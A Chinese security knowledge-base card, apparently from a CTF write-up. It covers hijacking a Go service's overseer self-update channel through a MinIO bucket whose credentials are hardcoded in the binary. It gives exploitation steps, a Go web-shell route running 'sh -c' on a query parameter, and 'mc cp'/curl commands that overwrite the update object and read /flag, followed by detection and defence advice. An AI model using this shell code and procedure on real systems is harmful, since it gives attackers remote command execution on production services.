---
id: web-golang-overseer-minio-update-binary-hijack-rce
title: Go 应用自更新通道劫持：overseer 从 MinIO 拉取 update 二进制，覆盖对象即可热重载执行恶意程序
type: scenario
domain: web
path: web/golang
technique: overseer-minio-update-binary-hijack
tags:
- golang
- gin
- overseer
- minio
- s3
- self-update
- supply-chain
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1084
  verified_at: '2026-12-12T18:07:47+08:00'
  notes: 已对照原文与图08/09/10核对：二进制中minio endpoint/access_key/secret_key/bucket=prodbucket/key=update、overseer Config{Program,Fetcher}、mc cp覆盖update、/shell?cmd=cat /flag回显flag均一致；二进制的secret已省略未写入卡；原文实测成功
url: /docs/web/golang/web-golang-overseer-minio-update-binary-hijack-rce/
draft: false
kb_aliases:
- overseer 热重载劫持
- MinIO 更新通道替换
- 对象存储自更新投毒
- prodbucket update 替换
- Gin 静态目录改根
- minio_admin 凭据硬编码
---

# 一句话结论

Go 服务用 `jpillora/overseer` 做热更新：`Fetcher` 是 `MinioFetcher`，启动/重载时从 MinIO 的 `prodbucket/update` 拉取新二进制并执行；MinIO 的 endpoint、access/secret key、bucket、key 硬编码在程序里且对象存储可达，攻击者用 `mc` 客户端以该凭据把恶意编译的二进制上传覆盖 `prodbucket/update`，应用下次热重载时就执行攻击者程序（原文实测 `/shell?cmd=cat /flag` 拿到 flag）。

# 原理

- **overseer 自更新模型**：`overseer.Run(overseer.Config{Program: program, Fetcher: fetcher})` 由 overseer 管理子进程生命周期；`Fetcher` 负责提供新版本程序（`Fetch()` 返回可执行文件），overseer 在重启/升级时用新二进制替换并重新拉起。安全性完全依赖 Fetcher 来源的可信度与完整性校验。
- **MinIO 作为更新源**：本例 `MinioFetcher{Bucket: "prodbucket", Key: "update", Endpoint: "127.0.0.1:9000", AccessKey: "minio_admin", SecretKey: ...}`，从对象存储读取 `prodbucket/update` 作为新版本二进制；凭据与路径以字符串形式编译进程序（`.data` 中可见）。
- **凭据泄露 → 对象覆盖**：攻击者取得程序/源码后提取 MinIO 凭据（或凭据本就在配置中弱口令），用 `mc alias set myminio <endpoint> <ak> <sk>` 连接，`mc ls/mirror` 下载现有源码与二进制，`mc cp main myminio/prodbucket/update` 覆盖更新对象。
- **热重载执行**：应用重启或 overseer 触发升级时，Fetcher 拉取被覆盖的 `update` 并作为新程序执行——攻击者的恶意 Go 程序获得与服务相同的权限，可直接加 `/shell?cmd=` 命令执行路由（原文）或改为 `gin.StaticFS("/", gin.Dir("/", true))` 暴露根文件系统。
- **为什么成立**：应用信任“对象存储中的 update”为合法新版本，未做签名/哈希校验；对象存储凭据权限过大且可从二进制提取；更新通道与业务在同一信任域。

# 触发条件

- 目标为使用 overseer（或类似自更新库）的 Go 服务，Fetcher 从对象存储/HTTP 拉取可执行文件。
- 攻击者可获得程序二进制/源码并提取对象存储凭据，或凭据本身可猜/可复用；对象存储端点可达。
- 凭据对更新 bucket 有写权限（本例 `minio_admin` 为管理员）。
- 服务会在启动/重载/升级时拉取并执行该对象。
- 无更新包签名、哈希白名单或双人审批。

# 利用步骤

1. 获取目标二进制（下载、镜像、泄露的构建产物等），`upx -d` 脱壳后字符串搜索或直接静态分析配置结构，提取 MinIO endpoint、access key、secret key、bucket、key（本例 `prodbucket/update`）。
2. 用 `mc` 客户端配置别名并验证权限：`mc alias set myminio <endpoint> <ak> <sk>`、`mc ls myminio`、`mc mirror myminio/ ./`，下载现有源码/二进制分析服务结构。
3. 编译恶意 Go 程序：保留原有逻辑，增加命令执行路由（`/shell?cmd=` 调 `exec.Command("sh","-c",cmd)`），或把 `gin.StaticFS("/", gin.Dir(".", true))` 改为 `gin.Dir("/", true)` 暴露根目录。
4. 上传覆盖：`mc cp main myminio/prodbucket/update`。
5. 等待应用重启/热重载（或主动触发重启），访问 `/shell?cmd=cat /flag` 或静态目录读取敏感文件，确认执行。

# PoC

恶意程序关键片段：

```go
g.GET("/shell", func(c *gin.Context) {
    command := c.DefaultQuery("cmd", "")
    out, err := exec.Command("sh", "-c", command).Output()
    if err != nil { c.String(500, "%v", err); return }
    c.String(200, fmt.Sprintf("Command Output:\n%s", out))
})
```

上线与覆盖：

```bash
go build -o main
mc cp main myminio/prodbucket/update
curl 'http://target:8080/shell?cmd=cat%20/flag'
```

说明：原文先 UPX 脱壳并从二进制提取 MinIO 配置，再用 `mc` 下载源码、编译并上传覆盖，成功回显 flag；本卡未复跑。

# 变体与关联

- 更新源可换成 S3/OSS/COS、HTTP 静态服务器、GitHub Release、内网 Nexus；只要“可写更新源 + 拉取即执行”即同构。
- 无凭据时攻击面转向更新 URL 的可控性（DNS/代理/存储桶策略错误）或签名校验缺失；也可利用 `overseer` 的 fetcher 路径穿越/重定向。
- 关联：[[pentest-initial-access-internal-software-download-replacement-watering-hole]]（替换内网软件分发包的水坑投递）、[[cloud-container-registry-polling-image-tag-repoison-escape]]（标签重打投毒）、[[ai-security-supply-chain-aws-toolkit-release-build-curl-overwrite]]（构建产物替换）。
- 边界：更新二进制有签名/哈希校验、bucket 只读或凭据权限受限、应用不自动重启、MinIO 不对攻击者网络可达时链失败。

# 检测与防御

- 检测：进程对对象存储的 `GetObject(update)` 后立即执行/重启；`prodbucket/update` 对象的 ETag/大小/更新时间异常变化；`mc` 客户端的 `PutObject` 审计日志；服务重启后出现未知路由或二进制哈希变化。
- 防御：更新包必须签名并在加载前验签；应用对更新 bucket 只读、使用最小权限凭据且不硬编码（密钥管理服务/工作负载身份）；更新对象开启版本化与不可变策略；监控对象覆盖与自更新事件；对出厂二进制做敏感字符串扫描。
